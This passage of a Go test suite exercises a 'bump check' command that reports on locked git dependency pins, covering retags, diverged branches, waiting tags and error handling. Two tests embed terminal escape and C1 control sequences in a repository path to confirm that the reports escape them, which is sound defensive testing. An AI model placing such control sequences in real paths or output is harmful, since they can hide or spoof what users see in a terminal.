	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0"), other.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

	p := bumpCheckJSON(t, dir, 0).Pins[0]
	if p.Status != "unchanged" || p.Error != "" {
		t.Fatalf("pin = %s (error %q), want unchanged without an error", p.Status, p.Error)
	}
	if len(p.Unfetched) != 0 {
		t.Errorf("unfetched = %q, want none: the base side already resolved the row-less source", p.Unfetched)
	}
}

func TestBumpCheckReportsACandidateThatCannotBeParsedAsAnError(t *testing.T) {
	r := fooRemote(t)
	r.release(30, "v1.1.0", map[string]string{".agentic-toolkit/catalog/stacks/s.yaml": "no_such_field: 1\n" + bumpFooStack})
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

	p := bumpCheckJSON(t, dir, 1).Pins[0]
	if p.Status != "error" || p.Error == "" {
		t.Errorf("pin = %s (error %q), want an error for a candidate stack that does not parse", p.Status, p.Error)
	}
}

func TestBumpCheckHumanReportEscapesControlCharactersFromACandidate(t *testing.T) {
	missing := "file://" + filepath.Join(t.TempDir(), "never\x1b[2K\x1b[1A.git")
	r := fooRemote(t)
	r.release(2, "v1.1.0", map[string]string{".agentic-toolkit/catalog/stacks/s.yaml": "extends:\n  - \"" + strings.ReplaceAll(missing, "\x1b", "\\e") + "/.agentic-toolkit/catalog/stacks/s.yaml@v1.0.0\"\n" + bumpFooStack})
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

	res := runBumpCheck(t, dir)
	if strings.Contains(res.stdout, "\x1b") {
		t.Errorf("the human report carries a raw escape:\n%q", res.stdout)
	}
	if !strings.Contains(res.stdout, "\\x1b[2K") {
		t.Errorf("the escape is not shown escaped:\n%q", res.stdout)
	}
}

func TestBumpCheckJSONEscapesC1ControlsFromACandidate(t *testing.T) {
	missing := "file://" + filepath.Join(t.TempDir(), "never\u009b2K.git")
	r := fooRemote(t)
	r.release(2, "v1.1.0", map[string]string{".agentic-toolkit/catalog/stacks/s.yaml": "extends:\n  - \"" + missing + "/.agentic-toolkit/catalog/stacks/s.yaml@v1.0.0\"\n" + bumpFooStack})
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

	res := runBumpCheck(t, dir, "--json")
	if strings.ContainsRune(res.stdout, '\u009b') {
		t.Errorf("the JSON report carries a raw C1 control:\n%q", res.stdout)
	}
	if !strings.Contains(res.stdout, `\u009b`) {
		t.Errorf("the control is not written as an escape:\n%q", res.stdout)
	}
}

// failingWriter is a stdout that refuses every write.
type failingWriter struct{}

func (failingWriter) Write([]byte) (int, error) { return 0, errors.New("write refused") }

func runBumpCheckTo(t *testing.T, dir string, stdout *failingWriter, args ...string) (int, string) {
	t.Helper()
	var errBuf bytes.Buffer
	env := isolatedEnv(t, dir, strings.NewReader(""), stdout, &errBuf)
	argv := append([]string{"bump", "check", "--cache", t.TempDir(), "--now", bumpNow.Format(time.RFC3339)}, args...)
	return cli.ExecuteApp(cli.Options{Env: env}, argv), errBuf.String()
}

func TestBumpCheckFailsWhenItCannotWriteItsReport(t *testing.T) {
	r := fooRemote(t)
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())
	for _, args := range [][]string{nil, {"--json"}} {
		code, stderr := runBumpCheckTo(t, dir, &failingWriter{}, args...)
		if code != 1 || !strings.Contains(stderr, "write refused") {
			t.Errorf("args %v: exit %d stderr %q, want 1 naming the refused write", args, code, stderr)
		}
	}
}

func TestBumpCheckRefusesWhatItCannotRead(t *testing.T) {
	r := fooRemote(t)
	t.Run("a --now that is not a time", func(t *testing.T) {
		dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())
		res := runBumpCheck(t, dir, "--now", "yesterday")
		if res.code == 0 || !strings.Contains(res.stderr, "RFC3339") {
			t.Errorf("exit %d stderr %q, want a refusal naming RFC3339", res.code, res.stderr)
		}
	})
	t.Run("a repository with no entry manifest", func(t *testing.T) {
		res := runBumpCheck(t, t.TempDir())
		if res.code != 1 || res.stderr == "" {
			t.Errorf("exit %d stderr %q, want a failure that says why", res.code, res.stderr)
		}
	})
	t.Run("a lockfile that does not parse", func(t *testing.T) {
		dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{cli.LockFileName: "version: [\n"})
		res := runBumpCheck(t, dir)
		if res.code != 1 || !strings.Contains(res.stderr, cli.LockFileName) {
			t.Errorf("exit %d stderr %q, want a failure naming the lockfile", res.code, res.stderr)
		}
	})
}

func TestBumpCheckOfAnEmptyLockfileReportsNoPins(t *testing.T) {
	r := fooRemote(t)
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, []lockfile.ResolvedSource{}...)

	res := runBumpCheck(t, dir)
	if res.code != 0 || strings.TrimSpace(res.stdout) != "no locked pins" {
		t.Errorf("exit %d stdout %q, want 0 and no locked pins", res.code, res.stdout)
	}
	if rep := bumpCheckJSON(t, dir, 0); len(rep.Pins) != 0 {
		t.Errorf("pins = %+v, want none", rep.Pins)
	}
}

func TestBumpCheckListsPinsByURLThenRefWhateverOrderTheLockfileHoldsThem(t *testing.T) {
	var remotes []bumpRemote
	for i := 0; i < 3; i++ {
		remotes = append(remotes, fooRemote(t))
	}
	sort.Slice(remotes, func(i, j int) bool { return remotes[i].repo.URL() < remotes[j].repo.URL() })
	var stacks, want []string
	var lockRows []lockfile.ResolvedSource
	// The refs descend while the urls ascend, so an order keyed on either alone
	// differs from the order keyed on both.
	for i, r := range remotes {
		ref := "v1.0." + strconv.Itoa(3-i)
		r.repo.Tag(ref, r.locked)
		r.repo.Tag("v1.0.9", r.locked)
		stacks = append(stacks, r.repo.URL()+"/.agentic-toolkit/catalog/stacks/s.yaml@"+ref)
		for _, rr := range []string{"v1.0.9", ref} {
			lockRows = append(lockRows, lockfile.ResolvedSource{URL: r.repo.URL(), Ref: rr, SHA: r.locked})
		}
		want = append(want, "git:"+r.repo.URL()+"@v1.0.9", "git:"+r.repo.URL()+"@"+ref)
	}
	// Within a url the refs ascend as strings: v1.0.N sorts before v1.0.9.
	for i := 0; i < len(want); i += 2 {
		want[i], want[i+1] = want[i+1], want[i]
	}
	// The lockfile holds the rows in descending order.
	for i, j := 0, len(lockRows)-1; i < j; i, j = i+1, j-1 {
		lockRows[i], lockRows[j] = lockRows[j], lockRows[i]
	}
	dir := bumpConsumer(t, stacks, "", map[string]string{}, lockRows...)

	rep := bumpCheckJSON(t, dir, 0)
	var got []string
	for _, p := range rep.Pins {
		got = append(got, p.ID)
	}
	if strings.Join(got, "\n") != strings.Join(want, "\n") {
		t.Errorf("pins listed as\n%s\nwant by url then ref\n%s", strings.Join(got, "\n"), strings.Join(want, "\n"))
	}
}

func TestBumpCheckListsNoFlagsAndNoTrailingBracketsForAPlainProposal(t *testing.T) {
	r := fooRemote(t)
	cand := r.release(30, "v1.1.0", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "two")})
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

	p := bumpCheckJSON(t, dir, cli.BumpCheckProposedExitCode).Pins[0]
	if len(p.Flags) != 0 {
		t.Errorf("flags = %q, want none for a plain minor proposal", p.Flags)
	}
	if len(p.Origins) != 1 || p.Origins[0] != cli.ConfigFileName {
		t.Errorf("origins = %q, want the entry manifest's own path %q", p.Origins, cli.ConfigFileName)
	}
	want := r.id() + ": proposed v1.1.0 (" + cand[:12] + "), dated " + bumpAgo(30).Format("2006-01-02")
	res := runBumpCheck(t, dir)
	if !strings.Contains(res.stdout, want+"\n") {
		t.Errorf("the pin's line is not exactly %q:\n%s", want, res.stdout)
	}
}

func TestBumpCheckNamesALocalStackAsTheOriginOfAPin(t *testing.T) {
	r := fooRemote(t)
	r.release(30, "v1.1.0", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "two")})
	dir := bumpConsumer(t, []string{"./.agentic-toolkit/catalog/stacks/mine.yaml"}, "", map[string]string{".agentic-toolkit/catalog/stacks/mine.yaml": "extends:\n  - " + r.stackRef("v1.0.0") + "\n"}, r.row())

	p := bumpCheckJSON(t, dir, cli.BumpCheckProposedExitCode).Pins[0]
	if len(p.Origins) != 1 || p.Origins[0] != "local:.agentic-toolkit/catalog/stacks/mine.yaml" {
		t.Errorf("origins = %q, want the local stack by its identifier", p.Origins)
	}
}

// tagAll tags commit with every name and pushes them in one step.
func (b bumpRemote) tagAll(t *testing.T, commit string, names []string) {
	t.Helper()
	args := []string{"-C", b.repo.Path(), "update-ref"}
	for _, n := range names {
		cmd := exec.Command("git", append(args, "refs/tags/"+n, commit)...)
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("tag %s: %v\n%s", n, err, out)
		}
	}
}

func TestBumpCheckDatesOnlyTheNewestFiftyTagsAndNeverProposesBeyondThem(t *testing.T) {
	r := fooRemote(t)
	old := r.repo.Commit(bumpAgo(30), "old", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "old")})
	young := r.repo.Commit(bumpAgo(1), "young", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "young")})
	r.tagAll(t, old, []string{"v1.1.0", "v1.2.0", "v1.3.0"})
	var youngTags []string
	for i := 4; i < 4+52; i++ {
		youngTags = append(youngTags, "v1."+strconv.Itoa(i)+".0")
	}
	r.tagAll(t, young, youngTags)
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

	p := bumpCheckJSON(t, dir, 0).Pins[0]
	if p.Status != "waiting" || p.CandidateRef != "v1.55.0" {
		t.Errorf("pin = %s %s, want waiting on v1.55.0: the eligible tags lie beyond the 50 newest", p.Status, p.CandidateRef)
	}
}

func TestBumpCheckWaitsOnTheNewestFiveTagsAndProposesTheSixth(t *testing.T) {
	r := fooRemote(t)
	old := r.repo.Commit(bumpAgo(30), "old", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "old")})
	young := r.repo.Commit(bumpAgo(1), "young", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "young")})
	r.tagAll(t, old, []string{"v1.1.0"})
	r.tagAll(t, young, []string{"v1.2.0", "v1.3.0", "v1.4.0", "v1.5.0", "v1.6.0"})
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

	p := bumpCheckJSON(t, dir, cli.BumpCheckProposedExitCode).Pins[0]
	if p.Status != "proposed" || p.CandidateRef != "v1.1.0" || p.Waiting == nil || p.Waiting.Ref != "v1.6.0" {
		t.Errorf("pin = %s %s waiting %+v, want v1.1.0 proposed beside v1.6.0 waiting", p.Status, p.CandidateRef, p.Waiting)
	}
}

func TestBumpCheckFlagsADivergedBranchAndProposesNothing(t *testing.T) {
	r := gitfixture.New(t)
	base := r.Commit(bumpAgo(70), "base", map[string]string{".agentic-toolkit/catalog/stacks/s.yaml": bumpFooStack, ".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "base")})
	locked := r.Commit(bumpAgo(60), "locked", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "locked")})
	r.Checkout("rewritten", base)
	rewritten := r.Commit(bumpAgo(30), "rewritten", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "rewritten")})
	r.Branch("main", rewritten)
	row := lockfile.ResolvedSource{URL: r.URL(), Ref: "main", SHA: locked}
	dir := bumpConsumer(t, []string{r.URL() + "/.agentic-toolkit/catalog/stacks/s.yaml@main"}, "", map[string]string{}, row)

	p := bumpCheckJSON(t, dir, 0).Pins[0]
	if p.Status != "floating" || !hasFlag(p.Flags, "diverged") || p.CandidateRef != "" {
		t.Errorf("pin = %s %q candidate %q, want floating, diverged and nothing proposed", p.Status, p.Flags, p.CandidateRef)
	}
	if res := runBumpCheck(t, dir); !strings.Contains(res.stdout, "  diverged: main no longer contains the locked "+locked[:12]) {
		t.Errorf("the human form does not explain the divergence:\n%s", res.stdout)
	}
}

func TestBumpCheckExplainsARetagInTheHumanReport(t *testing.T) {
	r := fooRemote(t)
	moved := r.repo.Commit(bumpAgo(40), "moved", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "moved")})
	r.repo.Tag("v1.0.0", moved)
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

	want := "  retagged: the remote's v1.0.0 points at " + moved[:12] + ", not the locked " + r.locked[:12]
	if res := runBumpCheck(t, dir); !strings.Contains(res.stdout, want) {
		t.Errorf("the human form does not explain the retag (want %q):\n%s", want, res.stdout)
	}
}

func TestBumpCheckDescribesEveryKindOfChangeAndWhatItReaches(t *testing.T) {
	childFiles := map[string]string{".agentic-toolkit/catalog/stacks/s.yaml": "hooks:\n  - guard\n", ".agentic-toolkit/catalog/hooks/guard.yaml": bumpHook("guard", "true")}
	locked := newBumpRemote(t, childFiles)
	child := lockfile.ResolvedSource{URL: locked.repo.URL(), Ref: "v1.0.0", SHA: locked.locked}
	r := newBumpRemote(t, map[string]string{
		".agentic-toolkit/catalog/stacks/s.yaml":       "skills:\n  - ref: foo\n    actions:\n      - copy: {from: $SOURCE/data/x.txt, to: $TARGET/x.txt}\n",
		".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "one"),
		"data/x.txt": "1",
	})
	r.release(30, "v1.1.0", map[string]string{
		".agentic-toolkit/catalog/stacks/s.yaml": "extends:\n  - " + locked.stackRef("v1.0.0") + "\nskills:\n  - ref: foo\n    actions:\n      - copy: {from: $SOURCE/data/x.txt, to: $TARGET/x.txt}\n",
		"data/x.txt":                             "2",
	})
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row(), child)

	res := runBumpCheck(t, dir)
	for _, want := range []string{
		"  modified skills/foo copies data/x.txt",
		"  modified stack " + r.repo.URL() + "/.agentic-toolkit/catalog/stacks/s.yaml",
		"  reaches git:" + locked.repo.URL() + "@v1.0.0: locked",
		"    executable: hooks/guard (hook)",
		"  executable: hooks/guard (hook)",
	} {
		if !strings.Contains(res.stdout, want) {
			t.Errorf("the report lacks %q:\n%s", want, res.stdout)
		}
	}
	p := bumpCheckJSON(t, dir, cli.BumpCheckProposedExitCode)
	for _, pin := range p.Pins {
		if pin.ID != r.id() {
			continue
		}
		if len(pin.Children) != 1 || pin.Children[0].Status != "locked" || pin.Children[0].EligibleAt != "" {
			t.Errorf("children = %+v, want the one locked source without dates", pin.Children)
		}
	}
}

func TestBumpCheckNamesWhatAnUpstreamOnlyPinIsReferencedFrom(t *testing.T) {
	inner := fooRemote(t)
	inner.release(30, "v1.1.0", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "two")})
	outer := newBumpRemote(t, map[string]string{".agentic-toolkit/catalog/stacks/o.yaml": "extends:\n  - " + inner.stackRef("v1.0.0") + "\n"})
	dir := bumpConsumer(t, []string{outer.repo.URL() + "/.agentic-toolkit/catalog/stacks/o.yaml@v1.0.0"}, "", map[string]string{}, outer.row(), inner.row())

	want := "  referenced only from: " + outer.repo.URL() + "/.agentic-toolkit/catalog/stacks/o.yaml@v1.0.0"
	if res := runBumpCheck(t, dir); !strings.Contains(res.stdout, want) {
		t.Errorf("the report lacks %q:\n%s", want, res.stdout)
	}
}

func TestBumpCheckListsAShadowedDefinitionInTheHumanReport(t *testing.T) {
	r := fooRemote(t)
	r.release(30, "v1.1.0", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "two")})
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "",
		map[string]string{".agentic-toolkit/definitions/skills/foo/SKILL.md": bumpSkill("foo", "the consumer's own")}, r.row())

	if res := runBumpCheck(t, dir); !strings.Contains(res.stdout, "  shadowed: skills/foo") {
		t.Errorf("the report does not list the shadowed definition:\n%s", res.stdout)
	}
}

func TestBumpCheckRefusesAStackNamedWithoutASource(t *testing.T) {
	r := fooRemote(t)
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

	res := runBumpCheck(t, dir, "--stack", "default")
	if res.code != 2 || !strings.Contains(res.stderr, "--stack requires --source") {
		t.Errorf("exit %d stderr %q, want 2 naming --source", res.code, res.stderr)
	}
}

func TestBumpCheckSaysWhenAYoungerVersionBesideTheProposedOneBecomesEligible(t *testing.T) {
	r := fooRemote(t)
	r.release(30, "v1.1.0", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "two")})
	young := r.release(1, "v1.2.0", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "three")})
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

	want := "  waiting: v1.2.0 (" + young[:12] + "), eligible " + bumpAgo(1).AddDate(0, 0, 7).Format("2006-01-02")
	if res := runBumpCheck(t, dir); !strings.Contains(res.stdout, want+"\n") {
		t.Errorf("the report lacks %q:\n%s", want, res.stdout)
	}
}

func TestBumpCheckSaysUntilWhenAWaitingChildBecomesEligible(t *testing.T) {
	r := fooRemote(t)
	r.release(30, "v1.1.0", map[string]string{".agentic-toolkit/catalog/stacks/s.yaml": "extends:\n  - " + r.stackRef("c1.0.0") + "\n" + bumpFooStack})
	r.release(2, "c1.0.0", map[string]string{".agentic-toolkit/catalog/stacks/s.yaml": "hooks:\n  - guard\n", ".agentic-toolkit/catalog/hooks/guard.yaml": bumpHook("guard", "false")})
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

	want := "  reaches git:" + r.repo.URL() + "@c1.0.0: waiting until " + bumpAgo(2).AddDate(0, 0, 7).Format("2006-01-02") + "\n"
	if res := runBumpCheck(t, dir); !strings.Contains(res.stdout, want) {
		t.Errorf("the report lacks %q:\n%s", want, res.stdout)
	}
}

func TestBumpCheckJudgesAQualifiedRefAsTheRefItNames(t *testing.T) {
	r := fooRemote(t)
	// A tag and a branch share the name v1.0.0, and only the branch moves on it.
	moved := r.repo.Commit(bumpAgo(30), "moved", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "two")})
	r.repo.Branch("v1.0.0", moved)
	tagged := r.release(20, "v1.1.0", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "three")})
	// Committing advances the remote's main, so it is put back.
	r.repo.Branch("main", moved)

	for _, tc := range []struct{ ref, candidateRef, candidateSHA string }{
		{"refs/heads/main", "refs/heads/main", moved},
		{"heads/main", "heads/main", moved},
		{"refs/heads/v1.0.0", "refs/heads/v1.0.0", moved},
		{"heads/v1.0.0", "heads/v1.0.0", moved},
		{"refs/tags/v1.0.0", "refs/tags/v1.1.0", tagged},
		{"tags/v1.0.0", "tags/v1.1.0", tagged},
		{"v1.0.0", "v1.1.0", tagged},
	} {
		t.Run(tc.ref, func(t *testing.T) {
			row := lockfile.ResolvedSource{URL: r.repo.URL(), Ref: tc.ref, SHA: r.locked}
			dir := bumpConsumer(t, []string{r.stackRef(tc.ref)}, "", map[string]string{}, row)

			rep := bumpCheckJSON(t, dir, cli.BumpCheckProposedExitCode)
			if len(rep.Pins) != 1 {
				t.Fatalf("pins = %+v", rep.Pins)
			}
			p := rep.Pins[0]
			if p.Status != "proposed" || p.Ref != tc.ref || p.CandidateRef != tc.candidateRef || p.CandidateSHA != tc.candidateSHA || p.Error != "" {
				t.Errorf("pin = %+v, want %s proposing %s at %s", p, tc.ref, tc.candidateRef, tc.candidateSHA)
			}
		})
	}
}

func TestBumpCheckKeepsTheQualifiedFormOfAWaitingTag(t *testing.T) {
	r := fooRemote(t)
	r.release(1, "v1.1.0", map[string]string{".agentic-toolkit/catalog/skills/foo/SKILL.md": bumpSkill("foo", "two")})
	row := lockfile.ResolvedSource{URL: r.repo.URL(), Ref: "refs/tags/v1.0.0", SHA: r.locked}
	dir := bumpConsumer(t, []string{r.stackRef("refs/tags/v1.0.0")}, "", map[string]string{}, row)

	p := bumpCheckJSON(t, dir, 0).Pins[0]
	if p.Status != "waiting" || p.CandidateRef != "refs/tags/v1.1.0" {
		t.Errorf("pin = %+v, want refs/tags/v1.1.0 waiting", p)
	}
}
